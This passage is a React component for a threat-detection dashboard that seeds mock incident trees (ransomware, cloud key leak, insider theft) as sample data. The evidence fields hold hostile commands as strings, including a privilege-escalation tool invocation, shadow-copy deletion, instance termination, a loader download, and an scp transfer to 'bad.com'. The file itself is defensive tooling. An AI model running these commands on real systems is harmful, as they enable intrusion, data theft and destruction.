import React, { useState, useEffect, useCallback, useMemo } from 'react';
import { Button } from '@/components/ui/button';
import { Input } from '@/components/ui/input';
import { Label } from '@/components/ui/label';
import { Textarea } from '@/components/ui/textarea';
import {
    Select,
    SelectContent,
    SelectItem,
    SelectTrigger,
    SelectValue,
} from '@/components/ui/select';
import { ScrollArea } from '@/components/ui/scroll-area';
import {
    Dialog as C2Dialog,
    DialogContent as C2DialogContent,
    DialogHeader,
    DialogTitle,
} from '@/components/ui/dialog';
import { ReactFlow, Background, Controls, MiniMap, type Node, type Edge, useNodesState, useEdgesState, Position } from '@xyflow/react';
import '@xyflow/react/dist/style.css';

// Types
interface Detection {
    _id: string;
    name: string;
    path_name: string;
    target: string;
    ip: string;
    machine_name: string;
    description?: string;
    notes?: string;
    status: 'open' | 'investigating' | 'resolved' | 'closed';
    severity: 'low' | 'medium' | 'high' | 'critical';
    detectionType: 'c2_beacon' | 'data_exfiltration' | 'lateral_movement' | 'privilege_escalation' | 'persistence' | 'other';
    timeline?: string;
    createdAt: string;
    updatedAt: string;
    level: number;
    path: string;
    isRoot: boolean;
    parent: string | null;
    evidence?: {
        commands?: string[];
        logs?: string[];
        files?: string[];
        network?: {
            domains?: string[];
        };
    };
}

// Mock Database
class MockDB {
    private key = 'c2_detections_v5';

    load(): Detection[] {
        const stored = localStorage.getItem(this.key);
        return stored ? JSON.parse(stored) : [];
    }

    save(data: Detection[]): void {
        localStorage.setItem(this.key, JSON.stringify(data));
    }

    generateId(): string {
        return 'evt-' + Math.random().toString(36).substr(2, 9);
    }

    create(data: Detection[], payload: Partial<Detection>, parentId: string | null = null): Detection {
        const id = this.generateId();
        let hierarchy = { level: 0, path: `/${id}`, isRoot: true, parent: null as string | null };

        if (parentId) {
            const parentDoc = this.findById(data, parentId);
            if (parentDoc) {
                hierarchy = {
                    level: parentDoc.level + 1,
                    path: `${parentDoc.path}/${id}`,
                    isRoot: false,
                    parent: parentId,
                };
            }
        }

        const newDoc: Detection = {
            ...payload,
            _id: id,
            ...hierarchy,
            name: payload.name || '',
            path_name: payload.path_name || '',
            target: payload.target || '',
            ip: payload.ip || '',
            machine_name: payload.machine_name || '',
            status: payload.status || 'open',
            severity: payload.severity || 'low',
            detectionType: payload.detectionType || 'other',
            timeline: payload.timeline || new Date().toISOString(),
            createdAt: new Date().toISOString(),
            updatedAt: new Date().toISOString(),
        } as Detection;

        data.push(newDoc);
        this.save(data);
        return newDoc;
    }

    update(data: Detection[], id: string, payload: Partial<Detection>): Detection | null {
        const index = data.findIndex((d) => d._id === id);
        if (index === -1) return null;
        data[index] = { ...data[index], ...payload, updatedAt: new Date().toISOString() };
        this.save(data);
        return data[index];
    }

    delete(data: Detection[], id: string): void {
        const doc = this.findById(data, id);
        if (!doc) return;
        const filtered = data.filter((d) => !d.path.startsWith(doc.path));
        this.save(filtered);
    }

    findById(data: Detection[], id: string): Detection | undefined {
        return data.find((d) => d._id === id);
    }

    findRoots(data: Detection[]): Detection[] {
        return data.filter((d) => d.isRoot).sort((a, b) => new Date(b.createdAt).getTime() - new Date(a.createdAt).getTime());
    }

    findChildren(data: Detection[], parentId: string): Detection[] {
        return data.filter((d) => d.parent === parentId).sort((a, b) => a.level - b.level);
    }
}

export const C2Channel: React.FC = () => {
    const db = React.useMemo(() => new MockDB(), []);
    const [detections, setDetections] = useState<Detection[]>(() => db.load());
    const [selectedId, setSelectedId] = useState<string | null>(null);
    const [collapsedNodes, setCollapsedNodes] = useState<Set<string>>(new Set());
    const [showFlowView, setShowFlowView] = useState<boolean>(false);
    const [modalOpen, setModalOpen] = useState(false);
    const [modalMode, setModalMode] = useState<'create' | 'edit'>('create');
    const [parentId, setParentId] = useState<string | null>(null);
    const [editId, setEditId] = useState<string | null>(null);

    // Form state
    const [formData, setFormData] = useState<{
        name: string;
        path_name: string;
        target: string;
        ip: string;
        machine_name: string;
        description: string;
        notes: string;
        status: 'open' | 'investigating' | 'resolved' | 'closed';
        severity: 'low' | 'medium' | 'high' | 'critical';
        detectionType: 'c2_beacon' | 'data_exfiltration' | 'lateral_movement' | 'privilege_escalation' | 'persistence' | 'other';
        evidence_commands: string;
        evidence_logs: string;
        evidence_files: string;
        evidence_domains: string;
    }>({
        name: '',
        path_name: '',
        target: '',
        ip: '',
        machine_name: '',
        description: '',
        notes: '',
        status: 'open',
        severity: 'low',
        detectionType: 'other',
        evidence_commands: '',
        evidence_logs: '',
        evidence_files: '',
        evidence_domains: '',
    });

    const resetData = useCallback(() => {
        const newDetections: Detection[] = [];
        const add = (data: Partial<Detection>, parentId: string | null = null): string => {
            const doc = db.create(newDetections, data as Detection, parentId);
            return doc._id;
        };

        // Scenario 1
        const r1 = add({
            name: 'Web Shell Upload via SQL Injection',
            path_name: 'initial_access/exploit_public_app',
            target: 'HR-Portal', ip: '10.20.1.50', machine_name: 'HR-WEB-01',
            severity: 'critical', status: 'investigating', detectionType: 'persistence',
            description: 'Detected .aspx file write in /images directory via POST request.',
            notes: 'Investigating source IP. Looks like an automated scanner initially.',
            evidence: { logs: ['POST /search.php?id=1 UNION SELECT... INTO OUTFILE'], files: ['logo_update.aspx'] }
        });
        const r1_c1 = add({ name: 'PowerShell Execution', path_name: 'execution/powershell', target: 'HR-Portal', ip: '10.20.1.50', machine_name: 'HR-WEB-01', severity: 'critical', status: 'open', detectionType: 'c2_beacon', description: 'Encoded PowerShell command detected.', notes: 'Base64 decode reveals connection to 45.33.x.x', evidence: { commands: ['powershell.exe -e JABjAG...'] } }, r1);
        const r1_c1_g1 = add({ name: 'Local Recon (Whoami)', path_name: 'discovery/system_owner', target: 'HR-Portal', ip: '10.20.1.50', machine_name: 'HR-WEB-01', severity: 'medium', status: 'open', detectionType: 'other', description: 'Adversary checking privileges.', notes: 'Running as NETWORK SERVICE', evidence: { commands: ['whoami /priv', 'net user'] } }, r1_c1);
        const r1_c1_g1_gg1 = add({ name: 'Privilege Escalation (Potato)', path_name: 'privilege_escalation/exploitation', target: 'HR-Portal', ip: '10.20.1.50', machine_name: 'HR-WEB-01', severity: 'high', status: 'open', detectionType: 'privilege_escalation', description: 'JuicyPotato exploit detected.', notes: 'Elevated to SYSTEM', evidence: { files: ['JuicyPotato.exe'], commands: ['JuicyPotato.exe -l 1337 -p cmd.exe'] } }, r1_c1_g1);
        const r1_c1_g1_gg1_ggg1 = add({ name: 'Lateral Move to DC', path_name: 'lateral_movement/pass_the_hash', target: 'DC-01', ip: '10.20.1.5', machine_name: 'CORP-DC-01', severity: 'critical', status: 'open', detectionType: 'lateral_movement', description: 'Mimikatz dump used to move to Domain Controller.', notes: 'ALERT: DC Compromised.', evidence: { network: { domains: ['SMB Traffic 445 -> 10.20.1.5'] } } }, r1_c1_g1_gg1);

        // ============================================
        // SCENARIO 2: Phishing -> Ransomware (L4)
        // ============================================
        const r2 = add({
            name: 'Suspicious Macro Execution',
            path_name: 'execution/user_execution',
            target: 'Workstation-Fin', ip: '10.50.4.12', machine_name: 'FIN-LPT-09',
            severity: 'high', status: 'resolved', detectionType: 'other',
            description: 'User executed macro in "Invoice_Urgent.docm".',
            notes: 'User confirmed they opened email from external sender.',
            evidence: { commands: ['winword.exe -> cmd.exe'] }
        });
        const r2_c1 = add({ name: 'Emotet Download', path_name: 'command_and_control/ingress', target: 'Workstation-Fin', ip: '10.50.4.12', machine_name: 'FIN-LPT-09', severity: 'high', status: 'resolved', detectionType: 'c2_beacon', description: 'Macro downloaded secondary payload.', notes: 'Emotet signature match.', evidence: { network: { domains: ['GET http://malicious-site.com/loader.exe'] } } }, r2);
        const r2_c1_g1 = add({ name: 'Cobalt Strike Beacon', path_name: 'command_and_control/beacon', target: 'Workstation-Fin', ip: '10.50.4.12', machine_name: 'FIN-LPT-09', severity: 'critical', status: 'closed', detectionType: 'c2_beacon', description: 'CS Beacon detected in memory.', notes: 'Beaconing every 60s.', evidence: { logs: ['Event ID 8: CreateRemoteThread'] } }, r2_c1);
        const r2_c1_g1_gg1 = add({ name: 'Ryuk Ransomware', path_name: 'impact/data_encrypted', target: 'Workstation-Fin', ip: '10.50.4.12', machine_name: 'FIN-LPT-09', severity: 'critical', status: 'closed', detectionType: 'other', description: 'Files renamed to .RYK', notes: 'Machine isolated.', evidence: { files: ['RyukReadMe.txt'] } }, r2_c1_g1);

        // ============================================
        // SCENARIO 3: Cloud IAM Leak (L4)
        // ============================================
        const r3 = add({
            name: 'AWS Access Key Leak',
            path_name: 'initial_access/valid_accounts',
            target: 'AWS-Console', ip: '172.16.0.1', machine_name: 'Cloud-Logs',
            severity: 'critical', status: 'open', detectionType: 'other',
            description: 'Root access key used from anomalous IP.',
            notes: 'Key was committed to public GitHub repo.',
            evidence: { logs: ['CloudTrail: ConsoleLogin Success (Root)'] }
        });
        const r3_c1 = add({ name: 'S3 Bucket Enumeration', path_name: 'discovery/cloud_service_discovery', target: 'AWS-API', ip: 'N/A', machine_name: 'Cloud-Logs', severity: 'medium', status: 'open', detectionType: 'data_exfiltration', description: 'ListBuckets API call from unknown IP.', notes: 'Enumerating storage.', evidence: { commands: ['aws s3 ls'] } }, r3);
        const r3_c1_g1 = add({ name: 'Data Exfiltration (S3)', path_name: 'exfiltration/transfer_cloud', target: 'S3-Customer-Data', ip: 'N/A', machine_name: 'S3-Bucket', severity: 'critical', status: 'open', detectionType: 'data_exfiltration', description: 'Mass download of Sensitive bucket.', notes: '150GB transfer out.', evidence: { logs: ['GetObject (All)'] } }, r3_c1);
        const r3_c1_g1_gg1 = add({ name: 'Compute Instance Termination', path_name: 'impact/resource_hijacking', target: 'EC2-Prod', ip: 'N/A', machine_name: 'EC2-Fleet', severity: 'high', status: 'open', detectionType: 'other', description: 'Attacker terminating instances to hide tracks.', notes: 'Production outage triggered.', evidence: { commands: ['aws ec2 terminate-instances'] } }, r3_c1_g1);

        // ============================================
        // SCENARIO 4: Supply Chain Attack (L5)
        // ============================================
        const r4 = add({
            name: 'Malicious Software Update',
            path_name: 'initial_access/supply_chain',
            target: 'Dev-Laptop', ip: '192.168.10.101', machine_name: 'DEV-001',
            severity: 'medium', status: 'investigating', detectionType: 'other',
            description: 'Unsigned binary executed after update.',
            notes: 'Vendor notification of compromise received.',
            evidence: { files: ['updater_v2.exe'] }
        });
        const r4_c1 = add({ name: 'DLL Sideloading', path_name: 'defense_evasion/hijack_execution_flow', target: 'Dev-Laptop', ip: '192.168.10.101', machine_name: 'DEV-001', severity: 'high', status: 'investigating', detectionType: 'persistence', description: 'Legitimate app loaded malicious DLL.', notes: 'version.dll spoofed.', evidence: { files: ['C:\\Program Files\\App\\version.dll'] } }, r4);
        const r4_c1_g1 = add({ name: 'C2 Beacon', path_name: 'command_and_control/web_service', target: 'Dev-Laptop', ip: '192.168.10.101', machine_name: 'DEV-001', severity: 'high', status: 'investigating', detectionType: 'c2_beacon', description: 'Traffic to unknown IP.', notes: 'HTTPS traffic with unique JA3 hash.', evidence: { network: { domains: ['45.55.x.x'] } } }, r4_c1);
        const r4_c1_g1_gg1 = add({ name: 'Shadow Copy Deletion', path_name: 'impact/inhibit_system_recovery', target: 'Dev-Laptop', ip: '192.168.10.101', machine_name: 'DEV-001', severity: 'critical', status: 'investigating', detectionType: 'other', description: 'vssadmin delete shadows.', notes: 'Precursor to ransomware.', evidence: { commands: ['vssadmin delete shadows /all'] } }, r4_c1_g1);

        // ============================================
        // SCENARIO 5: Insider Threat (L3)
        // ============================================
        const r5 = add({
            name: 'Impossible Travel (VPN)',
            path_name: 'initial_access/valid_accounts',
            target: 'VPN-GW', ip: '192.168.100.1', machine_name: 'VPN-01',
            severity: 'medium', status: 'open', detectionType: 'other',
            description: 'Login from North Korea.',
            notes: 'User is physically in New York.',
            evidence: { logs: ['Radius Auth Success'] }
        });
        const r5_c1 = add({ name: 'Git Repo Archive', path_name: 'collection/archive', target: 'Git-Server', ip: '10.5.5.5', machine_name: 'GIT-01', severity: 'high', status: 'open', detectionType: 'data_exfiltration', description: 'User archived entire repo.', notes: 'Zip file created in /tmp', evidence: { commands: ['tar -czvf source.tar.gz /src'] } }, r5);
        const r5_c1_g1 = add({ name: 'SCP Exfiltration', path_name: 'exfiltration/scp', target: 'Git-Server', ip: '10.5.5.5', machine_name: 'GIT-01', severity: 'critical', status: 'open', detectionType: 'data_exfiltration', description: 'File transferred via SSH.', notes: 'Transfer to external drop zone.', evidence: { commands: ['scp source.tar.gz user@bad.com:/tmp'] } }, r5_c1);

        setDetections(newDetections);
    }, [db]);

    useEffect(() => {
        if (detections.length === 0) {
            resetData();
        }
    }, [detections.length, resetData]);

    const toggleCollapse = (id: string) => {
        setCollapsedNodes((prev) => {
            const newSet = new Set(prev);
            if (newSet.has(id)) {
                newSet.delete(id);
            } else {
                newSet.add(id);
            }
            return newSet;
        });
    };

    const selectNode = (id: string) => {
        setSelectedId(id);
    };

    const openModal = (mode: 'create' | 'edit', contextId?: string) => {
        setModalMode(mode);
        setModalOpen(true);
        setFormData({
            name: '',
            path_name: '',
            target: '',
            ip: '',
            machine_name: '',
            description: '',
            notes: '',
            status: 'open',
            severity: 'low',
            detectionType: 'other',
            evidence_commands: '',
            evidence_logs: '',
            evidence_files: '',
            evidence_domains: '',
        });

        if (mode === 'create') {
            setParentId(contextId || null);
            setEditId(null);
        } else {
            const doc = db.findById(detections, contextId!);
            if (doc) {
                setEditId(contextId!);
                setParentId(null);
                setFormData({
                    name: doc.name,
                    path_name: doc.path_name,
                    target: doc.target,
                    ip: doc.ip,
                    machine_name: doc.machine_name,
                    description: doc.description || '',
                    notes: doc.notes || '',
                    status: doc.status,
                    severity: doc.severity,
                    detectionType: doc.detectionType,
                    evidence_commands: doc.evidence?.commands?.join('\n') || '',
                    evidence_logs: doc.evidence?.logs?.join('\n') || '',
                    evidence_files: doc.evidence?.files?.join('\n') || '',
                    evidence_domains: doc.evidence?.network?.domains?.join('\n') || '',
                });
            }
        }
    };

    const closeModal = () => {
        setModalOpen(false);
        setEditId(null);
        setParentId(null);
    };

    const handleFormSubmit = (e: React.FormEvent) => {
        e.preventDefault();
        const split = (str: string) => str.split('\n').map((s) => s.trim()).filter((s) => s);

        const payload: Partial<Detection> = {
            name: formData.name,
            path_name: formData.path_name,
            target: formData.target,
            ip: formData.ip,
            machine_name: formData.machine_name,
            description: formData.description,
            notes: formData.notes,
            status: formData.status,
            severity: formData.severity,
            detectionType: formData.detectionType,
            timeline: new Date().toISOString(),
            evidence: {
                commands: split(formData.evidence_commands),
                logs: split(formData.evidence_logs),
                files: split(formData.evidence_files),
                network: { domains: split(formData.evidence_domains) },
            },
        };

        const updatedDetections = [...detections];
        if (editId) {
            db.update(updatedDetections, editId, payload);
            setSelectedId(editId);
        } else {
            db.create(updatedDetections, payload, parentId);
        }
        setDetections(updatedDetections);
        closeModal();
    };

    const deleteNode = (id: string) => {
        if (confirm('Warning: Deleting this node will recursively delete all its children. Continue?')) {
            const updatedDetections = [...detections];
            db.delete(updatedDetections, id);
            setDetections(updatedDetections);
            if (selectedId === id) {
                setSelectedId(null);
            }
        }
    };

    const renderTreeNode = (doc: Detection): React.ReactNode => {
        const children = db.findChildren(detections, doc._id);
        const hasChildren = children.length > 0;
        const isCollapsed = collapsedNodes.has(doc._id);
        const isSelected = selectedId === doc._id;

        let color = '#94a3b8';
        if (doc.severity === 'critical') color = '#ef4444';
        else if (doc.severity === 'high') color = '#f97316';
        else if (doc.severity === 'medium') color = '#eab308';
        else if (doc.severity === 'low') color = '#22c55e';

        return (
            <div key={doc._id} className="mb-0.5">
                <div
                    className={`group flex items-center px-3 py-2.5 rounded-md cursor-pointer transition-all duration-150 ${isSelected
                        ? 'bg-blue-500/20 border border-blue-500/50 shadow-md shadow-blue-500/10'
                        : 'hover:bg-white/5 hover:border-white/10 border border-transparent'
                        }`}
                    onClick={() => selectNode(doc._id)}
                >
                    {hasChildren && (
                        <button
                            className="w-6 h-6 mr-2 flex items-center justify-center text-xs rounded hover:bg-white/10 transition-colors text-gray-400 hover:text-white"
                            onClick={(e) => {
                                e.stopPropagation();
                                toggleCollapse(doc._id);
                            }}
                        >
                            {isCollapsed ? '▶' : '▼'}
                        </button>
                    )}
                    {!hasChildren && <div className="w-6 mr-2" />}
                    <div className="w-2.5 h-2.5 rounded-full mr-3 flex-shrink-0 shadow-sm" style={{ backgroundColor: color, boxShadow: `0 0 8px ${color}40` }} />
                    <div className="flex-1 min-w-0">
                        <div className="text-sm font-medium truncate text-slate-200 group-hover:text-white">{doc.name}</div>
                        <div className="text-xs text-gray-500 flex gap-2 mt-0.5">
                            <span className="font-mono">{doc.ip || 'N/A'}</span>
                            <span className="text-gray-600">•</span>
                            <span className="capitalize">{doc.detectionType.replace(/_/g, ' ')}</span>
                            {doc.level > 0 && (
                                <>
                                    <span className="text-gray-600">•</span>
                                    <span>L{doc.level}</span>
                                </>
                            )}
                        </div>
                    </div>
                </div>
                {hasChildren && !isCollapsed && (
                    <div className="ml-6 mt-0.5 border-l-2 border-gray-700/50 pl-3 space-y-0.5">
                        {children.map((child) => renderTreeNode(child))}
                    </div>
                )}
            </div>
        );
    };

    const selectedDoc = selectedId ? db.findById(detections, selectedId) : null;
    const roots = db.findRoots(detections);

    const getSeverityColor = (severity: string) => {
        const colors = {
            critical: 'bg-red-500/15 text-red-400 border-red-500/30',
            high: 'bg-orange-500/15 text-orange-400 border-orange-500/30',
            medium: 'bg-yellow-500/15 text-yellow-400 border-yellow-500/30',
            low: 'bg-green-500/15 text-green-400 border-green-500/30',
        };
        return colors[severity as keyof typeof colors] || colors.low;
    };

    // Tree colors - each root tree gets a unique color theme
    const treeColors = [
        { border: '#3b82f6', glow: 'rgba(59, 130, 246, 0.4)', edge: '#3b82f6', bg: 'rgba(59, 130, 246, 0.1)' },   // Blue
        { border: '#10b981', glow: 'rgba(16, 185, 129, 0.4)', edge: '#10b981', bg: 'rgba(16, 185, 129, 0.1)' },   // Emerald
        { border: '#f59e0b', glow: 'rgba(245, 158, 11, 0.4)', edge: '#f59e0b', bg: 'rgba(245, 158, 11, 0.1)' },   // Amber
        { border: '#ec4899', glow: 'rgba(236, 72, 153, 0.4)', edge: '#ec4899', bg: 'rgba(236, 72, 153, 0.1)' },   // Pink
        { border: '#8b5cf6', glow: 'rgba(139, 92, 246, 0.4)', edge: '#8b5cf6', bg: 'rgba(139, 92, 246, 0.1)' },   // Purple
        { border: '#06b6d4', glow: 'rgba(6, 182, 212, 0.4)', edge: '#06b6d4', bg: 'rgba(6, 182, 212, 0.1)' },     // Cyan
        { border: '#ef4444', glow: 'rgba(239, 68, 68, 0.4)', edge: '#ef4444', bg: 'rgba(239, 68, 68, 0.1)' },     // Red
    ];

    // Flow: map detections to nodes/edges with horizontal tree layout (parent left, children right)
    const initialFlowData = useMemo(() => {
        const nodes: Node[] = [];
        const edges: Edge[] = [];

        // Build tree structure
        const childrenMap = new Map<string, Detection[]>();
        const nodeToRoot = new Map<string, string>(); // Maps each node to its root
        
        // Group children by parent
        for (const d of detections) {
            if (d.parent) {
                const children = childrenMap.get(d.parent) || [];
                children.push(d);
                childrenMap.set(d.parent, children);
            }
        }

        // Get root nodes
        const rootNodes = detections.filter(d => d.isRoot);
        
        // Assign root to each node (for coloring)
        const assignRoot = (nodeId: string, rootId: string) => {
            nodeToRoot.set(nodeId, rootId);
            const children = childrenMap.get(nodeId) || [];
            children.forEach(c => assignRoot(c._id, rootId));
        };
        rootNodes.forEach(root => assignRoot(root._id, root._id));

        // Map root ID to color index
        const rootColorMap = new Map<string, number>();
        rootNodes.forEach((root, idx) => {
            rootColorMap.set(root._id, idx % treeColors.length);
        });

        const nodeWidth = 220;
        const nodeHeight = 90;
        const horizontalGap = 280; // Space between levels (left to right)
        const verticalGap = 40;    // Space between siblings (top to bottom)

        // Calculate subtree height recursively (for vertical stacking)
        const getSubtreeHeight = (nodeId: string): number => {
            const children = childrenMap.get(nodeId) || [];
            if (children.length === 0) return nodeHeight;
            
            let totalHeight = 0;
            children.forEach((child, idx) => {
                totalHeight += getSubtreeHeight(child._id);
                if (idx < children.length - 1) totalHeight += verticalGap;
            });
            return Math.max(nodeHeight, totalHeight);
        };

        // Position nodes - parent on left, children on right (VERTICAL FLOW)
        const nodePositions = new Map<string, { x: number; y: number }>();
        
        const positionSubtree = (nodeId: string, x: number, centerY: number) => {
            nodePositions.set(nodeId, { x, y: centerY - nodeHeight / 2 });
            
            const children = childrenMap.get(nodeId) || [];
            if (children.length === 0) return;

            // Calculate total height needed for children
            let totalChildrenHeight = 0;
            const childHeights: number[] = [];
            children.forEach((child, idx) => {
                const h = getSubtreeHeight(child._id);
                childHeights.push(h);
                totalChildrenHeight += h;
                if (idx < children.length - 1) totalChildrenHeight += verticalGap;
            });

            // Position children centered vertically to the right of parent
            let childY = centerY - totalChildrenHeight / 2;
            children.forEach((child, idx) => {
                const childCenterY = childY + childHeights[idx] / 2;
                positionSubtree(child._id, x + horizontalGap, childCenterY);
                childY += childHeights[idx] + verticalGap;
            });
        };

        // Position all trees stacked vertically (one above another)
        let treeStartY = 100;
        const treeGap = 100;
        
        rootNodes.forEach((root) => {
            const treeHeight = getSubtreeHeight(root._id);
            const treeCenterY = treeStartY + treeHeight / 2;
            positionSubtree(root._id, 100, treeCenterY);
            treeStartY += treeHeight + treeGap;
        });

        // Get OS icon based on machine name
        const getOSIcon = (machineName: string) => {
            const name = machineName.toLowerCase();
            if (name.includes('dc') || name.includes('server') || name.includes('web') || name.includes('git')) {
                return '🖥️';
            } else if (name.includes('cloud') || name.includes('aws') || name.includes('s3') || name.includes('ec2')) {
                return '☁️';
            } else {
                return '💻';
            }
        };

        // Create nodes with calculated positions and tree-based colors
        for (const d of detections) {
            const pos = nodePositions.get(d._id);
            if (!pos) continue;

            const rootId = nodeToRoot.get(d._id) || d._id;
            const colorIdx = rootColorMap.get(rootId) || 0;
            const colorTheme = treeColors[colorIdx];

            // Level indicator
            const levelLabel = d.isRoot ? '🌳 ROOT' : `→ Level ${d.level}`;
            const levelBadgeColor = d.isRoot ? '#22c55e' : colorTheme.border;

            // Determine handle positions based on whether node has parent/children
            const hasParent = !!d.parent;
            const hasChildren = (childrenMap.get(d._id) || []).length > 0;
            
            let sourcePosition: Position = Position.Right;
            let targetPosition: Position = Position.Left;
            
            // For horizontal flow: handles on left/right
            if (hasParent) {
                targetPosition = Position.Left;
            }
            if (hasChildren) {
                sourcePosition = Position.Right;
            }

            // Get children count for flow display
            const childrenCount = (childrenMap.get(d._id) || []).length;
            const flowInfo = childrenCount > 0 ? `→ ${childrenCount} child${childrenCount > 1 ? 'ren' : ''}` : '→ End';

            nodes.push({
                id: d._id,
                position: pos,
                sourcePosition,
                targetPosition,
                type: d.isRoot ? 'input' : 'default',
                data: {
                    label: (
                        <div 
                            className="relative rounded-xl border-2 px-4 py-3 cursor-pointer hover:scale-105 transition-all duration-200"
                            style={{ 
                                borderColor: colorTheme.border,
                                boxShadow: `0 4px 25px ${colorTheme.glow}, inset 0 1px 0 rgba(255,255,255,0.1)`,
                                background: `linear-gradient(135deg, #1a1f2e 0%, #0f1419 100%)`,
                                width: nodeWidth,
                                minHeight: nodeHeight,
                            }}
                            onClick={() => {
                                setSelectedId(d._id);
                                setShowFlowView(false);
                            }}
                        >
                            {/* Level Badge */}
                            <div 
                                className="absolute -top-3 left-3 px-2 py-0.5 rounded-full text-[9px] font-bold z-10"
                                style={{ 
                                    backgroundColor: levelBadgeColor,
                                    color: '#fff',
                                    boxShadow: `0 2px 8px ${colorTheme.glow}`
                                }}
                            >
                                {levelLabel}
                            </div>
                            
                            {/* Flow Direction Indicator */}
                            <div 
                                className="absolute -top-3 right-3 px-2 py-0.5 rounded-full text-[8px] font-bold"
                                style={{ 
                                    backgroundColor: colorTheme.border,
                                    color: '#fff',
                                    boxShadow: `0 2px 8px ${colorTheme.glow}`
                                }}
                            >
                                {flowInfo}
                            </div>
                            
                            <div className="flex items-start gap-3 mt-1 pt-1">
                                <div className="text-2xl flex-shrink-0">{getOSIcon(d.machine_name)}</div>
                                <div className="flex-1 min-w-0">
                                    <div className="font-bold text-sm text-white truncate leading-tight">{d.name}</div>
                                    <div className="text-[10px] mt-1.5 font-mono" style={{ color: colorTheme.border }}>
                                        {d.ip || 'N/A'} @ {d.machine_name || 'Unknown'}
                                    </div>
                                </div>
                            </div>

                            {/* Severity indicator */}
                            <div className="mt-3 flex items-center gap-2 pt-1 border-t" style={{ borderColor: 'rgba(255,255,255,0.1)' }}>
                                <div 
                                    className="w-2 h-2 rounded-full flex-shrink-0"
                                    style={{ 
                                        backgroundColor: d.severity === 'critical' ? '#ef4444' : 
                                                        d.severity === 'high' ? '#f97316' : 
                                                        d.severity === 'medium' ? '#eab308' : '#22c55e',
                                        boxShadow: d.severity === 'critical' ? '0 0 8px #ef4444' : 
                                                   d.severity === 'high' ? '0 0 6px #f97316' : 
                                                   d.severity === 'medium' ? '0 0 4px #eab308' : '0 0 4px #22c55e'
                                    }}
                                />
                                <span className="text-[9px] font-semibold uppercase" style={{ 
                                    color: d.severity === 'critical' ? '#ef4444' : 
                                           d.severity === 'high' ? '#f97316' : 
                                           d.severity === 'medium' ? '#eab308' : '#22c55e'
                                }}>
                                    {d.severity}
                                </span>
                            </div>
                        </div>
                    ),
                },
                style: { border: 'none', background: 'transparent', padding: 0 },
            });
        }

        // Create edges - same color as tree, with labels showing relationship
        for (const d of detections) {
            if (d.parent) {
                const rootId = nodeToRoot.get(d._id) || d._id;
                const colorIdx = rootColorMap.get(rootId) || 0;
                const colorTheme = treeColors[colorIdx];

                edges.push({
                    id: `${d.parent}->${d._id}`,
                    source: d.parent,
                    target: d._id,
                    type: 'smoothstep',
                    animated: false,
                    style: { stroke: colorTheme.edge, strokeWidth: 2.5 },
                    markerEnd: { type: 'arrowclosed' as any, color: colorTheme.edge, width: 20, height: 20 },
                    label: 'child',
                    labelStyle: { fill: colorTheme.edge, fontSize: 10, fontWeight: 600 },
                    labelBgStyle: { fill: '#0f172a', fillOpacity: 0.85 },
                    labelBgPadding: [5, 5] as [number, number],
                    labelBgBorderRadius: 4,
                });
            }
        }

        return { flowNodes: nodes, flowEdges: edges };
        // eslint-disable-next-line react-hooks/exhaustive-deps
    }, [detections]);

    // Manage nodes and edges state for dragging
    const [nodes, setNodes, onNodesChange] = useNodesState(initialFlowData.flowNodes);
    const [edges, setEdges, onEdgesChange] = useEdgesState(initialFlowData.flowEdges);

    // Update nodes/edges when detections change
    useEffect(() => {
        setNodes(initialFlowData.flowNodes);
        setEdges(initialFlowData.flowEdges);
    }, [initialFlowData.flowNodes, initialFlowData.flowEdges, setNodes, setEdges]);

    return (
        <div className="flex h-full max-h-[100vh] bg-gradient-to-br from-[#0f172a] to-[#1e293b] text-slate-100 rounded-lg border border-white/10 overflow-hidden shadow-2xl">
            {/* Sidebar */}
            <div className="w-[420px] min-w-[320px] border-r border-white/10 flex flex-col bg-[#1e293b]/95 backdrop-blur-sm">
                <div className="p-4 border-b border-white/10 flex justify-between items-center bg-gradient-to-r from-black/30 to-black/10">
                    <div className="flex items-center gap-2">
                        <div className="text-xl">🛡️</div>
                        <h3 className="font-bold text-base tracking-tight">CyberOps C2</h3>
                    </div>
                    <div className="flex gap-2">
                        <Button
                            size="sm"
                            variant="outline"
                            onClick={() => setShowFlowView((s) => !s)}
                            className="text-xs h-8 px-3 bg-white/5 border-white/20 hover:bg-white/10 hover:border-white/30"
                        >
                           {showFlowView ? 'Details View' : 'Flow Chart View'}
                        </Button>

                        <Button
                            size="sm"
                            onClick={() => openModal('create')}
                            className="text-xs h-8 px-3 bg-emerald-500/20 hover:bg-emerald-500/30 border border-emerald-500/30 text-emerald-300"
                        >
                            + Root
                        </Button>
                    </div>
                </div>
                <ScrollArea className="flex-1 p-3">
                    {roots.length > 0 ? (
                        <div className="space-y-1">
                            {roots.map((root) => renderTreeNode(root))}
                        </div>
                    ) : (
                        <div className="flex flex-col items-center justify-center h-full text-gray-500 py-12">
                            <div className="text-4xl mb-3 opacity-50">📋</div>
                            <p className="text-sm">No detections</p>
                            <p className="text-xs text-gray-600 mt-1">Click + Root to create</p>
                        </div>
                    )}
                </ScrollArea>
            </div>

            {/* Main Content */}
            <div className="flex-1 overflow-auto p-2 bg-gradient-to-br from-[#0f172a]/50 to-transparent">
                {showFlowView ? (
                    <div className="h-[calc(100vh)] rounded-md border border-white/10 overflow-hidden bg-black/20">
                        <ReactFlow 
                            nodes={nodes} 
                            edges={edges} 
                            onNodesChange={onNodesChange}
                            onEdgesChange={onEdgesChange}
                            nodesDraggable={true}
                            nodesConnectable={false}
                            elementsSelectable={true}
                            fitView
                            className="bg-transparent"
                            attributionPosition="bottom-left"
                            defaultEdgeOptions={{
                                type: 'smoothstep',
                                animated: false,
                                style: { strokeWidth: 2 },
                            }}
                        >
                            <Background gap={16} size={1} color="#1f2937" />
                            <MiniMap pannable zoomable nodeStrokeColor="#94a3b8" nodeColor="#111827" />
                            <Controls />
                        </ReactFlow>
                    </div>
                ) : selectedDoc ? (
                    <>
                        <div className="mb-6 border-b border-white/10 pb-5">
                            <div className="flex justify-between items-start gap-4">
                                <div className="flex-1">
                                    <div className="flex flex-wrap gap-2 mb-4">
                                        <span className={`px-3 py-1.5 rounded-md text-xs font-bold border uppercase tracking-wide ${getSeverityColor(selectedDoc.severity)}`}>
                                            {selectedDoc.severity}
                                        </span>
                                        <span className="px-3 py-1.5 rounded-md text-xs bg-slate-800/80 text-slate-200 border border-slate-700/50 capitalize">
                                            {selectedDoc.status}
                                        </span>
                                        {selectedDoc.level > 0 && (
                                            <span className="px-3 py-1.5 rounded-md text-xs bg-slate-800/80 text-slate-400 border border-slate-700/50">
                                                Level {selectedDoc.level}
                                            </span>
                                        )}
